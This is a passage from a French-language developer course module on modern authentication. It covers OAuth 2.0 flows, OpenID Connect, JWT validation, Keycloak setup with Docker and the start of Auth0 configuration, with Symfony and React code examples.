# Sécurité Avancée (OAuth2, SSO)

## Objectifs pédagogiques

À l'issue de ce module, vous serez capable de :

- Comprendre les principes fondamentaux d'OAuth 2.0 et OpenID Connect
- Différencier authentification et autorisation dans un contexte moderne
- Implémenter un flux d'authentification OAuth2 avec Symfony
- Intégrer un Identity Provider (Keycloak, Auth0) dans une application
- Sécuriser une application React avec OAuth2/OIDC
- Mettre en place un système de Single Sign-On (SSO)
- Appliquer les bonnes pratiques de sécurité (PKCE, MFA)
- Gérer les tokens JWT de manière sécurisée

## Introduction : Pourquoi l'authentification moderne est-elle essentielle ?

Imaginez que vous travaillez dans un grand immeuble de bureaux. Dans les années 1990, chaque entreprise de l'immeuble
avait sa propre réception avec son propre badge d'accès. Si vous deviez travailler avec trois entreprises différentes,
vous aviez trois badges différents, trois mots de passe à retenir, trois processus de sécurité distincts.

Aujourd'hui, l'immeuble moderne a évolué : une seule réception centrale vérifie votre identité, puis vous donne des
passes temporaires pour accéder aux différentes entreprises selon vos besoins. Vous n'avez qu'une seule carte d'identité
à présenter, et le système gère automatiquement vos autorisations.

C'est exactement ce que fait OAuth 2.0 dans le monde numérique : il permet à vos utilisateurs de s'authentifier une fois
et d'accéder à de multiples services sans ressaisir leurs identifiants. Mais ce n'est que la partie émergée de l'
iceberg.

Dans un contexte professionnel, vous devrez gérer :

- Des applications web, mobiles et API qui doivent partager l'authentification
- Des intégrations avec des services tiers (Google, GitHub, Microsoft)
- Des exigences de sécurité strictes (authentification à deux facteurs, rotation des mots de passe)
- Des architectures microservices où chaque service doit valider l'identité

OAuth 2.0 et OpenID Connect ne sont pas de simples protocoles d'authentification : ce sont des standards industriels qui
résolvent ces problématiques complexes de manière élégante et sécurisée.

## Notions abordées et correspondance avec le REAC

Ce module couvre les compétences suivantes du référentiel CDA :

**Compétence 1 : Développer la partie back-end d'une application web ou web mobile**

- Sécuriser les accès à l'application (C1.5)
- Mettre en œuvre des mécanismes d'authentification et d'autorisation

**Compétence 3 : Développer la partie front-end d'une application web ou web mobile**

- Sécuriser la communication entre le front-end et le back-end (C3.4)

**Compétences transversales**

- Implémenter des standards de l'industrie
- Appliquer les principes de sécurité by design
- Documenter les flux d'authentification

### Liste des notions abordées

1. Authentification vs Autorisation
2. OAuth 2.0 : concepts et flows
3. OpenID Connect (OIDC)
4. JSON Web Tokens (JWT)
5. Identity Providers (Keycloak, Auth0)
6. Implémentation Symfony
7. Implémentation React
8. Single Sign-On (SSO)
9. Sécurisation avancée (PKCE, MFA)
10. Bonnes pratiques de sécurité

---

## 10.1 Introduction à l'authentification moderne

### L'histoire du gardien et du concierge

Permettez-moi de vous raconter l'histoire de deux employés qui travaillent dans le même bâtiment.

**Le gardien** (Authentication) se tient à l'entrée. Son travail est simple : vérifier que vous êtes bien qui vous
prétendez être. Il regarde votre badge, compare votre photo, et vous laisse entrer. Il répond à la question : "Qui
êtes-vous ?"

**Le concierge** (Authorization) travaille à l'intérieur. Une fois que le gardien vous a laissé entrer, le concierge
vérifie ce que vous avez le droit de faire. Pouvez-vous accéder à la salle de réunion du 5ème étage ? Pouvez-vous
utiliser l'imprimante couleur ? Il répond à la question : "Qu'avez-vous le droit de faire ?"

Ces deux rôles sont distincts mais complémentaires. C'est la même chose dans nos applications.

### Authentification vs Autorisation

> Authentication : Qui êtes-vous ?
> Authorization : Que pouvez-vous faire ?

**L'authentification** vérifie l'identité de l'utilisateur. Vous prouvez que vous êtes bien Alice en fournissant un mot
de passe, une empreinte digitale, ou un code reçu par SMS.

**L'autorisation** détermine ce qu'Alice a le droit de faire une fois authentifiée. Peut-elle supprimer des
utilisateurs ? Modifier les prix ? Accéder aux données confidentielles ?

### L'évolution des méthodes d'authentification

Revenons en arrière pour comprendre comment nous en sommes arrivés là.

#### Les années 2000 : Sessions et cookies

```php
// Authentification traditionnelle (simplifié)
if (password_verify($password, $hashedPassword)) {
    // On stocke l'ID utilisateur dans la session
    $_SESSION['user_id'] = $user->getId();
    $_SESSION['username'] = $user->getUsername();
}
```

Cette approche fonctionne bien pour une seule application web monolithique. Mais elle pose problème quand :

- Vous avez plusieurs applications (web, mobile, API)
- Vous voulez permettre à des applications tierces d'accéder aux données
- Vous devez gérer des millions d'utilisateurs

#### Les années 2010 : Tokens et API

Avec l'essor des applications mobiles et des architectures microservices, un nouveau besoin émerge : comment
authentifier un utilisateur sur plusieurs services sans partager le mot de passe ?

C'est là qu'interviennent les **tokens** : des jetons temporaires qui prouvent votre identité sans révéler vos
identifiants.

Pensez à un festival : vous achetez un billet (authentification), puis on vous donne un bracelet (token). Ce bracelet
vous permet d'entrer et sortir du festival sans devoir reprouver votre identité à chaque fois.

### Sessions vs Tokens

<tabs>
<tab title="Sessions (Stateful)">

**Principe** : Le serveur stocke les informations de session

```php
// Côté serveur : stockage en session
$_SESSION['user_id'] = 42;
$_SESSION['roles'] = ['ROLE_USER', 'ROLE_ADMIN'];

// À chaque requête, on vérifie la session
if (isset($_SESSION['user_id'])) {
    $user = $userRepository->find($_SESSION['user_id']);
}
```

**Avantages**

- Simple à implémenter
- Révocation instantanée (suppression de la session)
- Données sensibles restent sur le serveur

**Inconvénients**

- Difficile à scaler (partage de sessions entre serveurs)
- Incompatible avec les applications mobiles
- Nécessite de la mémoire serveur

</tab>
<tab title="Tokens (Stateless)">

**Principe** : Le client stocke toutes les informations nécessaires

```javascript
// Le client reçoit un token JWT
const token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...";

// À chaque requête, le client envoie le token
fetch('/api/users', {
    headers: {
        'Authorization': `Bearer ${token}`
    }
});
```

**Avantages**

- Scalable (pas de stockage serveur)
- Compatible mobile et SPA
- Utilisable entre différents domaines

**Inconvénients**

- Révocation complexe
- Taille plus importante
- Doit être stocké de manière sécurisée

</tab>
</tabs>

### Principe de sécurité : moindre privilège

Imaginez que vous confiez vos clés à un ami pour qu'il arrose vos plantes pendant vos vacances. Vous lui donnez :

- La clé de l'appartement
- Le code du portail
- Mais pas la clé du coffre-fort

C'est le **principe de moindre privilège** : donner uniquement les droits nécessaires pour accomplir une tâche, rien de
plus.

En sécurité applicative, cela se traduit par :

- Un utilisateur lambda ne peut que consulter les données
- Un modérateur peut modifier certains contenus
- Un administrateur peut tout faire

```php
// Symfony : vérification des permissions
#[IsGranted('ROLE_ADMIN')]
public function deleteUser(User $user): Response
{
    // Seuls les admins peuvent supprimer des utilisateurs
    $this->entityManager->remove($user);
    $this->entityManager->flush();
    
    return new JsonResponse(['status' => 'deleted']);
}
```

> **Conseil** : Toujours partir du principe qu'un utilisateur n'a aucun droit, puis ajouter explicitement les
> permissions nécessaires. C'est plus sûr que de tout autoriser par défaut et d'interdire certaines actions.

---

## 10.2 OAuth 2.0 : concepts fondamentaux

### L'analogie du service de voiturier

Imaginez que vous arrivez dans un grand hôtel avec votre voiture de luxe. Vous voulez que le voiturier gare votre
voiture, mais vous ne voulez pas lui donner vos clés complètes (il pourrait fouiller dans la boîte à gants, utiliser la
carte essence, etc.).

Heureusement, votre voiture moderne possède une **clé de voiturier** : elle permet de démarrer la voiture et de la
garer, mais elle ne donne pas accès au coffre, ne permet pas de dépasser 30 km/h, et ne peut pas ouvrir la boîte à
gants.

**OAuth 2.0 fonctionne exactement comme une clé de voiturier** : il permet à une application tierce (le voiturier)
d'accéder à certaines de vos ressources (garer la voiture) sans lui donner un accès complet (vos clés principales).

### Les quatre rôles d'OAuth 2.0

Comprenons les acteurs en jeu avec un exemple concret : vous voulez permettre à une application de gestion de photos
d'accéder à vos photos Google Drive.

```plantuml
@startuml
!define RECTANGLE class

skinparam componentStyle rectangle
skinparam defaultTextAlignment center

rectangle "Resource Owner\n(Vous)\nPropriétaire des photos" as RO
rectangle "Client\n(Application photos)\nVeut accéder aux photos" as Client
rectangle "Authorization Server\n(Google Auth)\nVérifie votre identité" as AS
rectangle "Resource Server\n(Google Drive)\nStocke vos photos" as RS

RO -down-> Client : "1. J'utilise\nl'application"
Client -right-> AS : "2. Demande\nd'autorisation"
AS -up-> RO : "3. Demande\nde consentement"
RO -down-> AS : "4. J'accepte"
AS -left-> Client : "5. Token d'accès"
Client -down-> RS : "6. Accès aux photos\navec le token"

@enduml
```

**1. Resource Owner (Propriétaire de la ressource)**

- C'est vous, l'utilisateur
- Vous possédez les données (photos sur Google Drive)
- Vous décidez qui peut y accéder

**2. Client (Application cliente)**

- L'application de gestion de photos
- Elle veut accéder à vos ressources
- Elle agit en votre nom, mais avec votre permission

**3. Authorization Server (Serveur d'autorisation)**

- Le service d'authentification de Google
- Il vérifie votre identité
- Il demande votre consentement
- Il génère les tokens d'accès

**4. Resource Server (Serveur de ressources)**

- Google Drive qui héberge vos photos
- Il vérifie que le token est valide
- Il fournit les données si le token est autorisé

### Les flows d'autorisation

OAuth 2.0 propose plusieurs "flows" (flux), adaptés à différents types d'applications. Pensez-y comme différents
itinéraires pour aller du point A au point B : tous arrivent au même endroit, mais certains sont plus adaptés selon
votre mode de transport.

#### Authorization Code Flow (Le plus sécurisé)

C'est le flux recommandé pour les applications web traditionnelles. Voici comment cela fonctionne :

```plantuml
@startuml
autonumber

actor "Utilisateur" as User
participant "Application\n(Client)" as App
participant "Serveur\nAuth" as Auth
participant "API\n(Ressources)" as API

User -> App : Clique sur "Se connecter avec Google"
App -> Auth : Redirection vers /authorize\n+ client_id + redirect_uri + scope
Auth -> User : Page de login Google
User -> Auth : Login + mot de passe
Auth -> User : "App veut accéder à vos photos.\nAutoriser ?"
User -> Auth : J'accepte
Auth -> App : Redirection avec code=ABC123
App -> Auth : POST /token\ncode=ABC123 + client_secret
Auth -> App : {access_token, refresh_token}
App -> API : GET /photos\nAuthorization: Bearer token
API -> App : Photos JSON

@enduml
```

**Pourquoi deux étapes (code puis token) ?**

Cette double étape est essentielle pour la sécurité. Le code d'autorisation transite par le navigateur (donc
potentiellement visible), mais il est inutile sans le `client_secret` qui reste sécurisé sur le serveur.

C'est comme un chèque bancaire : le numéro du chèque seul ne sert à rien, il faut aussi la signature (le secret) pour
l'encaisser.

```php
// Symfony : étape 1 - Redirection vers l'Authorization Server
public function connect(ClientRegistry $clientRegistry): Response
{
    // Redirige vers Google OAuth
    return $clientRegistry
        ->getClient('google')
        ->redirect([
            'profile', // scope : informations du profil
            'email',   // scope : adresse email
        ]);
}

// Symfony : étape 2 - Callback après authentification
public function connectCallback(
    ClientRegistry $clientRegistry,
    Request $request
): Response {
    $client = $clientRegistry->getClient('google');
    
    try {
        // Échange le code contre un access token
        $user = $client->fetchUser();
        
        // Le token est récupéré automatiquement par le bundle
        // et peut être stocké pour utilisation ultérieure
        
        return new JsonResponse([
            'email' => $user->getEmail(),
            'name' => $user->getName(),
        ]);
    } catch (IdentityProviderException $e) {
        // Gestion d'erreur
        return new JsonResponse([
            'error' => 'Authentication failed'
        ], 401);
    }
}
```

**Contexte de ce code** : Dans Symfony, le bundle KnpUOAuth2ClientBundle simplifie l'implémentation d'OAuth2. La méthode
`connect()` initialise le flux en redirigeant l'utilisateur vers Google. Google authentifie l'utilisateur, puis le
redirige vers `connectCallback()` avec un code d'autorisation. Le bundle échange automatiquement ce code contre un token
et récupère les informations utilisateur.

#### Client Credentials Flow (Machine-to-machine)

Ce flux est utilisé quand une application (et non un utilisateur) veut accéder à des ressources. Par exemple, un service
de sauvegarde automatique qui accède à vos données toutes les nuits.

```plantuml
@startuml
participant "Application\n(Client)" as App
participant "Serveur\nAuth" as Auth
participant "API" as API

App -> Auth : POST /token\nclient_id + client_secret
Auth -> App : {access_token}
App -> API : GET /data\nAuthorization: Bearer token
API -> App : Données

@enduml
```

```php
// Exemple : accès API machine-to-machine
$client = new \GuzzleHttp\Client();

// Récupération du token
$response = $client->post('https://auth.example.com/token', [
    'form_params' => [
        'grant_type' => 'client_credentials',
        'client_id' => 'mon-service-backup',
        'client_secret' => 'secret-super-securise',
        'scope' => 'read:data'
    ]
]);

$token = json_decode($response->getBody())->access_token;

// Utilisation du token pour accéder à l'API
$dataResponse = $client->get('https://api.example.com/data', [
    'headers' => [
        'Authorization' => 'Bearer ' . $token
    ]
]);
```

**Contexte** : Ce code illustre un accès de service à service sans intervention utilisateur. Un service de backup
s'authentifie avec ses propres credentials pour obtenir un token, puis utilise ce token pour accéder aux données. Pas de
redirection, pas d'interface utilisateur.

### Access Token et Refresh Token

Revenons à l'analogie du festival. Quand vous achetez votre billet :

**Access Token** = Votre bracelet du jour

- Durée de vie courte (quelques heures, comme votre bracelet qui n'est valable qu'une journée)
- Permet d'accéder aux ressources
- S'il est volé, l'attaquant n'a accès que pendant quelques heures

**Refresh Token** = Votre billet pour toute la semaine

- Durée de vie longue (plusieurs jours ou semaines)
- Permet d'obtenir un nouveau access token sans re-authentification
- Plus précieux, donc stocké de manière plus sécurisée
- Peut être révoqué par le serveur

```plantuml
@startuml
participant "Client" as C
participant "Auth Server" as AS
participant "API" as API

C -> AS : Login initial
AS -> C : access_token (exp: 1h)\nrefresh_token (exp: 30j)

== 55 minutes plus tard ==
C -> API : GET /data + access_token
API -> C : Données

== 1h30 plus tard ==
C -> API : GET /data + access_token
API -> C : 401 Unauthorized (token expiré)
C -> AS : POST /token\ngrant_type=refresh_token\nrefresh_token=...
AS -> C : nouveau access_token (exp: 1h)
C -> API : GET /data + nouveau access_token
API -> C : Données

@enduml
```

```javascript
// React : gestion automatique du refresh token
class TokenService {
    async getValidToken() {
        const accessToken = localStorage.getItem('access_token');
        const expiresAt = localStorage.getItem('expires_at');

        // Vérifier si le token est encore valide
        if (Date.now() < expiresAt) {
            return accessToken;
        }

        // Token expiré, on utilise le refresh token
        const refreshToken = localStorage.getItem('refresh_token');

        const response = await fetch('/oauth/token', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                grant_type: 'refresh_token',
                refresh_token: refreshToken,
                client_id: 'mon-app'
            })
        });

        const data = await response.json();

        // Stocker le nouveau token
        localStorage.setItem('access_token', data.access_token);
        localStorage.setItem('expires_at',
            Date.now() + (data.expires_in * 1000)
        );

        // Si un nouveau refresh token est fourni, le stocker
        if (data.refresh_token) {
            localStorage.setItem('refresh_token',
                data.refresh_token
            );
        }

        return data.access_token;
    }
}
```

**Contexte de ce code** : Cette classe JavaScript gère automatiquement le cycle de vie des tokens. Avant chaque appel
API, elle vérifie si l'access token est encore valide. S'il est expiré, elle utilise le refresh token pour en obtenir un
nouveau, de manière transparente pour l'utilisateur. Attention : stocker des tokens dans localStorage n'est pas la
solution la plus sécurisée (nous verrons les alternatives plus tard).

### Scopes et permissions

Les **scopes** (portées) définissent précisément ce qu'une application peut faire avec votre compte. C'est comme donner
un trousseau de clés : chaque clé ouvre une porte différente.

Lorsque vous vous connectez avec Google, vous avez peut-être vu :

```
Cette application demande l'autorisation de :
☑ Voir votre adresse email
☑ Voir vos informations de profil
☑ Accéder à votre Google Drive (lecture seule)
```

Chacune de ces lignes correspond à un **scope** :

```javascript
const scopes = [
    'openid',              // Authentification de base
    'profile',             // Informations du profil
    'email',               // Adresse email
    'https://www.googleapis.com/auth/drive.readonly'
    // Lecture seule Google Drive
];
```

> **Bonne pratique** : Demandez toujours le minimum de scopes nécessaires. Si votre application affiche juste le nom de
> l'utilisateur, ne demandez pas l'accès à ses emails ou à son drive.

```php
// Symfony : définition des scopes nécessaires
// config/packages/knpu_oauth2_client.yaml
knpu_oauth2_client:
    clients:
        google:
            type: google
            client_id: '%env(OAUTH_GOOGLE_CLIENT_ID)%'
            client_secret: '%env(OAUTH_GOOGLE_CLIENT_SECRET)%'
            redirect_route: connect_google_check
            redirect_params: {}
            # Scopes demandés (principe de moindre privilège)
            scopes:
                - openid
                - profile
                - email
```

**Contexte** : Ce fichier de configuration Symfony définit les scopes (permissions) que votre application demandera à
Google. En limitant aux scopes strictement nécessaires, vous respectez la vie privée de vos utilisateurs et augmentez la
confiance.

---

## 10.3 OpenID Connect (OIDC)

### De OAuth 2.0 à OpenID Connect

OAuth 2.0 est excellent pour l'**autorisation** (donner accès à des ressources), mais il n'a pas été conçu pour l'*
*authentification** (prouver qui vous êtes).

Reprenons l'analogie du voiturier. OAuth 2.0 vous donne une clé pour garer la voiture, mais elle ne dit pas qui vous
êtes. Le voiturier sait qu'il peut garer la voiture, mais il ne sait pas si c'est M. Dupont ou Mme Martin qui lui a
confié.

**OpenID Connect (OIDC)** est une extension d'OAuth 2.0 qui ajoute une couche d'identité. C'est comme si la clé de
voiturier comportait aussi votre photo et votre nom.

> OpenID Connect = OAuth 2.0 + Couche d'identité

### L'ID Token : votre carte d'identité numérique

Avec OIDC, en plus de l'access token, vous recevez un **ID Token**. C'est un jeton qui contient vos informations d'
identité.

```plantuml
@startuml
participant "Client" as C
participant "OIDC Server" as OIDC
participant "API" as API

C -> OIDC : Login
OIDC -> C : ID Token (qui vous êtes)\n+ Access Token (ce que vous pouvez faire)
note right
ID Token contient :
- email
- nom
- photo
- ...
end note

C -> C : Décode l'ID Token\n→ affiche "Bienvenue, Alice"

C -> API : GET /data\nAuthorization: Bearer access_token
API -> C : Données protégées

@enduml
```

### Structure d'un JWT (JSON Web Token)

Les ID Tokens et Access Tokens utilisent souvent le format **JWT** (prononcé "jotte"). Un JWT est composé de trois
parties séparées par des points :

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFsaWNlIERv ZSIsImlhdCI6MTUxNjIzOTAyMn0.
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

**Partie 1 : Header** (en rouge dans l'exemple ci-dessus)

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

Indique l'algorithme de signature utilisé.

**Partie 2 : Payload** (en bleu)

```json
{
  "sub": "1234567890",
  "name": "Alice Doe",
  "email": "alice@example.com",
  "iat": 1516239022,
  "exp": 1516242622
}
```

Contient les informations (claims) sur l'utilisateur.

**Partie 3 : Signature** (en vert)
C'est une signature cryptographique qui garantit que le token n'a pas été modifié.

```php
// Symfony : décodage d'un JWT
use Firebase\JWT\JWT;
use Firebase\JWT\Key;

public function verifyToken(string $token): array
{
    try {
        // Clé publique pour vérifier la signature
        // (fournie par le serveur d'autorisation)
        $publicKey = file_get_contents('/path/to/public.key');
        
        // Décodage et vérification
        $decoded = JWT::decode(
            $token,
            new Key($publicKey, 'RS256')
        );
        
        // Vérifications supplémentaires
        $now = time();
        if ($decoded->exp < $now) {
            throw new \Exception('Token expiré');
        }
        
        if ($decoded->iss !== 'https://auth.example.com') {
            throw new \Exception('Émetteur non reconnu');
        }
        
        return [
            'user_id' => $decoded->sub,
            'email' => $decoded->email,
            'name' => $decoded->name,
            'roles' => $decoded->roles ?? []
        ];
        
    } catch (\Exception $e) {
        throw new \Exception('Token invalide : ' . $e->getMessage());
    }
}
```

**Contexte de ce code** : Ce code PHP montre comment valider et décoder un JWT. La vérification de la signature garantit
que le token n'a pas été falsifié. Les vérifications de `exp` (expiration) et `iss` (issuer/émetteur) sont des contrôles
de sécurité essentiels. Ce token décodé contient toutes les informations sur l'utilisateur.

### UserInfo Endpoint

En plus de l'ID Token, OIDC fournit un endpoint `/userinfo` où vous pouvez récupérer des informations détaillées sur
l'utilisateur.

```javascript
// React : récupération des informations utilisateur
async function getUserInfo(accessToken) {
    const response = await fetch(
        'https://auth.example.com/userinfo',
        {
            headers: {
                'Authorization': `Bearer ${accessToken}`
            }
        }
    );

    const userInfo = await response.json();

    /*
    Exemple de réponse :
    {
        "sub": "248289761001",
        "name": "Alice Doe",
        "given_name": "Alice",
        "family_name": "Doe",
        "email": "alice@example.com",
        "email_verified": true,
        "picture": "https://example.com/alice.jpg",
        "locale": "fr-FR"
    }
    */

    return userInfo;
}
```

**Contexte** : Le endpoint `/userinfo` permet de récupérer des informations à jour sur l'utilisateur même après l'
émission du token. C'est utile si les informations ont changé (nouveau nom, nouvelle photo de profil).

### Discovery : le fichier de configuration automatique

OIDC standardise un endpoint `/.well-known/openid-configuration` qui décrit tous les endpoints et capacités du serveur.

```javascript
// Récupération automatique de la configuration
async function getOIDCConfiguration() {
    const response = await fetch(
        'https://auth.example.com/.well-known/openid-configuration'
    );

    const config = await response.json();

    /*
    {
        "issuer": "https://auth.example.com",
        "authorization_endpoint": 
            "https://auth.example.com/authorize",
        "token_endpoint": 
            "https://auth.example.com/token",
        "userinfo_endpoint": 
            "https://auth.example.com/userinfo",
        "jwks_uri": 
            "https://auth.example.com/.well-known/jwks.json",
        "scopes_supported": [
            "openid", "profile", "email"
        ],
        "response_types_supported": [
            "code", "token", "id_token"
        ]
    }
    */

    return config;
}
```

**Contexte** : Ce fichier JSON décrit toute la configuration du serveur OIDC. Les bibliothèques clientes peuvent
l'utiliser pour se configurer automatiquement, sans que vous ayez à saisir manuellement chaque URL. C'est le principe
de "convention over configuration".

> **Conseil** : Toujours utiliser discovery quand c'est possible. Cela rend votre code plus robuste aux changements de
> configuration du serveur.

---

## 10.4 Keycloak : Identity Provider open source

### Qu'est-ce qu'un Identity Provider ?

Imaginons que vous gérez un complexe résidentiel avec plusieurs immeubles. Au lieu d'avoir un gardien différent pour
chaque immeuble (ce qui serait coûteux et inefficace), vous créez un poste de sécurité central.

**Keycloak est ce poste de sécurité central pour vos applications.**

Il gère :

- L'authentification (qui peut entrer)
- L'autorisation (qui peut faire quoi)
- La gestion des utilisateurs
- Les connexions sociales (Google, Facebook, GitHub)
- Le Single Sign-On (SSO)
- L'authentification multi-facteurs (MFA)

### Installation avec Docker

La façon la plus simple de démarrer avec Keycloak est d'utiliser Docker.

```yaml
# docker-compose.yml
version: '3.8'

services:
  keycloak:
    image: quay.io/keycloak/keycloak:23.0
    container_name: keycloak
    environment:
      # Compte admin initial
      KEYCLOAK_ADMIN: admin
      KEYCLOAK_ADMIN_PASSWORD: admin123

      # Configuration de la base de données
      KC_DB: postgres
      KC_DB_URL: jdbc:postgresql://keycloak-db:5432/keycloak
      KC_DB_USERNAME: keycloak
      KC_DB_PASSWORD: keycloak_password

      # Mode développement
      KC_HEALTH_ENABLED: true
      KC_METRICS_ENABLED: true
    command:
      - start-dev
    ports:
      - "8080:8080"
    depends_on:
      - keycloak-db
    networks:
      - keycloak-network

  keycloak-db:
    image: postgres:15
    container_name: keycloak-db
    environment:
      POSTGRES_DB: keycloak
      POSTGRES_USER: keycloak
      POSTGRES_PASSWORD: keycloak_password
    volumes:
      - keycloak_data:/var/lib/postgresql/data
    networks:
      - keycloak-network

volumes:
  keycloak_data:

networks:
  keycloak-network:
    driver: bridge
```

**Contexte de cette configuration** : Ce fichier Docker Compose crée deux services : Keycloak lui-même et sa base de
données PostgreSQL. Le mode `start-dev` active le mode développement qui est moins sécurisé mais plus pratique pour
apprendre. En production, vous utiliseriez `start` et configureriez HTTPS.

Démarrez Keycloak :

```bash
docker-compose up -d
```

Accédez à l'interface admin : `http://localhost:8080`
Login : `admin` / `admin123`

### Concepts de base : Realms, Clients, Users, Roles

```plantuml
@startuml
package "Keycloak" {
    rectangle "Realm: mon-entreprise" as realm {
        rectangle "Client: app-web" as client1
        rectangle "Client: app-mobile" as client2
        rectangle "Client: api-backend" as client3
        
        rectangle "Users" as users {
            actor "Alice" as alice
            actor "Bob" as bob
            actor "Charlie" as charlie
        }
        
        rectangle "Roles" as roles {
            card "admin" as role1
            card "user" as role2
            card "moderator" as role3
        }
    }
}

alice -down-> role1 : a le rôle
bob -down-> role2 : a le rôle
charlie -down-> role3 : a le rôle

client1 .down.> users : authentifie
client2 .down.> users : authentifie
client3 .down.> users : authentifie

@enduml
```

**Realm** : Un espace isolé pour un ensemble d'applications

- Pensez-y comme un "tenant" ou un "environnement"
- Chaque realm a ses propres utilisateurs, rôles, clients
- Exemple : `dev`, `staging`, `production`

**Client** : Une application qui utilise Keycloak

- Votre application web React
- Votre API Symfony
- Votre application mobile

**Users** : Les utilisateurs de vos applications

- Stockés dans Keycloak
- Ou fédérés depuis un annuaire externe (LDAP, Active Directory)

**Roles** : Les rôles attribués aux utilisateurs

- `admin`, `user`, `moderator`, etc.
- Peuvent être au niveau du realm ou du client

### Configuration étape par étape

#### Étape 1 : Créer un Realm

<procedure title="Création d'un Realm" id="create-realm">
<step>Se connecter à la console admin Keycloak</step>
<step>Cliquer sur le menu déroulant en haut à gauche (actuellement "master")</step>
<step>Cliquer sur "Create realm"</step>
<step>
Saisir le nom du realm : <code>mon-app</code>
</step>
<step>Cliquer sur "Create"</step>
</procedure>

#### Étape 2 : Créer un Client pour l'application React

<procedure title="Configuration du Client" id="create-client">
<step>Dans le realm "mon-app", aller dans "Clients"</step>
<step>Cliquer sur "Create client"</step>
<step>
<b>General Settings</b>
<list>
<li>Client ID: <code>react-app</code></li>
<li>Client type: OpenID Connect</li>
</list>
</step>
<step>
<b>Capability config</b>
<list>
<li>Client authentication: OFF (application publique)</li>
<li>Authorization: OFF</li>
<li>Standard flow: ON (Authorization Code)</li>
<li>Direct access grants: ON (pour les tests)</li>
</list>
</step>
<step>
<b>Login settings</b>
<list>
<li>Valid redirect URIs: <code>http://localhost:3000/*</code></li>
<li>Valid post logout redirect URIs: <code>http://localhost:3000</code></li>
<li>Web origins: <code>http://localhost:3000</code></li>
</list>
</step>
</procedure>

> **Note importante** : Un client "public" (comme une SPA React) ne peut pas garder de secret de manière sécurisée
> puisque tout le code s'exécute dans le navigateur. C'est pourquoi on active PKCE (que nous verrons plus tard) pour
> sécuriser le flux.

#### Étape 3 : Créer un Client pour l'API Symfony

<procedure title="Client Confidentiel" id="create-backend-client">
<step>Créer un nouveau client avec l'ID <code>symfony-api</code></step>
<step>
<b>Capability config</b>
<list>
<li>Client authentication: ON (client confidentiel)</li>
<li>Standard flow: OFF</li>
<li>Service accounts roles: ON (pour Client Credentials)</li>
</list>
</step>
<step>Sauvegarder et noter le <b>Client Secret</b> généré</step>
</procedure>

**Contexte** : Un backend peut stocker un secret de manière sécurisée (dans les variables d'environnement),
contrairement à un frontend. C'est pourquoi on active "Client authentication" pour générer un client secret.

#### Étape 4 : Créer des utilisateurs de test

<procedure title="Création d'utilisateurs" id="create-users">
<step>Aller dans "Users" → "Add user"</step>
<step>
Créer un utilisateur :
<list>
<li>Username: <code>alice</code></li>
<li>Email: <code>alice@example.com</code></li>
<li>First name: Alice</li>
<li>Last name: Doe</li>
<li>Email verified: ON</li>
</list>
</step>
<step>Sauvegarder</step>
<step>Aller dans l'onglet "Credentials"</step>
<step>
Définir un mot de passe :
<list>
<li>Password: <code>alice123</code></li>
<li>Temporary: OFF</li>
</list>
</step>
</procedure>

#### Étape 5 : Créer des rôles

<procedure title="Gestion des rôles" id="create-roles">
<step>Aller dans "Realm roles" → "Create role"</step>
<step>Créer les rôles : <code>admin</code>, <code>user</code>, <code>moderator</code></step>
<step>Retourner dans "Users" → sélectionner Alice</step>
<step>Onglet "Role mapping" → "Assign role"</step>
<step>Assigner le rôle <code>user</code> à Alice</step>
</procedure>

### Federation d'identité avec Google

Keycloak peut déléguer l'authentification à des fournisseurs externes comme Google, GitHub, Facebook.

<procedure title="Configurer Google Login" id="setup-google-login">
<step>
Créer un projet Google Cloud et des credentials OAuth 2.0
<list>
<li>Aller sur <code>https://console.cloud.google.com</code></li>
<li>Créer un projet</li>
<li>Activer "Google+ API"</li>
<li>Créer des identifiants OAuth 2.0</li>
<li>Authorized redirect URIs: 
<code>http://localhost:8080/realms/mon-app/broker/google/endpoint</code>
</li>
</list>
</step>
<step>
Dans Keycloak, aller dans "Identity providers"
</step>
<step>Sélectionner "Google"</step>
<step>
Configuration :
<list>
<li>Client ID: (copié depuis Google Cloud)</li>
<li>Client Secret: (copié depuis Google Cloud)</li>
</list>
</step>
<step>Sauvegarder</step>
</procedure>

Maintenant, sur la page de login Keycloak, un bouton "Sign in with Google" apparaîtra.

### Personnalisation du thème

Keycloak permet de personnaliser l'apparence de la page de login pour qu'elle corresponde à votre charte graphique.

```
keycloak/
└── themes/
    └── mon-theme/
        ├── login/
        │   ├── theme.properties
        │   ├── resources/
        │   │   ├── css/
        │   │   │   └── styles.css
        │   │   └── img/
        │   │       └── logo.png
        │   └── template.ftl
        └── account/
            └── ...
```

**Configuration du thème** :

```properties
# theme.properties
parent=keycloak
import=common/keycloak
styles=css/login.css css/styles.css
logo=img/logo.png
logoUrl=https://www.monentreprise.com
```

```css
/* styles.css - personnalisation */
.login-pf body {
    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
}

#kc-header-wrapper {
    background-color: white;
    padding: 20px;
    border-radius: 8px;
}

.btn-primary {
    background-color: #667eea;
    border-color: #667eea;
}

.btn-primary:hover {
    background-color: #5568d3;
}
```

**Contexte** : Cette configuration crée un thème personnalisé pour Keycloak. Le système de thèmes utilise FreeMarker (
`.ftl`) pour les templates. En héritant du thème `keycloak`, vous ne redéfinissez que ce que vous voulez modifier.

---

## 10.5 Auth0 : solution managée

### Pourquoi Auth0 ?

Keycloak est puissant mais nécessite de l'hébergement et de la maintenance. **Auth0** est une alternative "Software as a
Service" (SaaS) qui gère tout pour vous.

C'est comme comparer :

- **Keycloak** = Acheter une voiture (vous êtes propriétaire, mais vous devez l'entretenir)
- **Auth0** = Utiliser Uber (vous payez à l'usage, pas de maintenance)

### Avantages d'Auth0

- Aucun hébergement à gérer
- Mises à jour automatiques
- Haute disponibilité garantie
- Support professionnel
- Intégrations préconfigurées
- Monitoring et analytics inclus

### Création d'un compte et configuration

<procedure title="Premiers pas avec Auth0" id="auth0-setup">
<step>
Créer un compte sur <code>https://auth0.com</code>
</step>
<step>Créer un "Tenant" (équivalent d'un Realm Keycloak)</step>
<step>
Créer une "Application" de type "Single Page Application"
<list>
<li>Name: Mon App React</li>
<li>Allowed Callback URLs: <code>http://localhost:3000/callback</code></li>
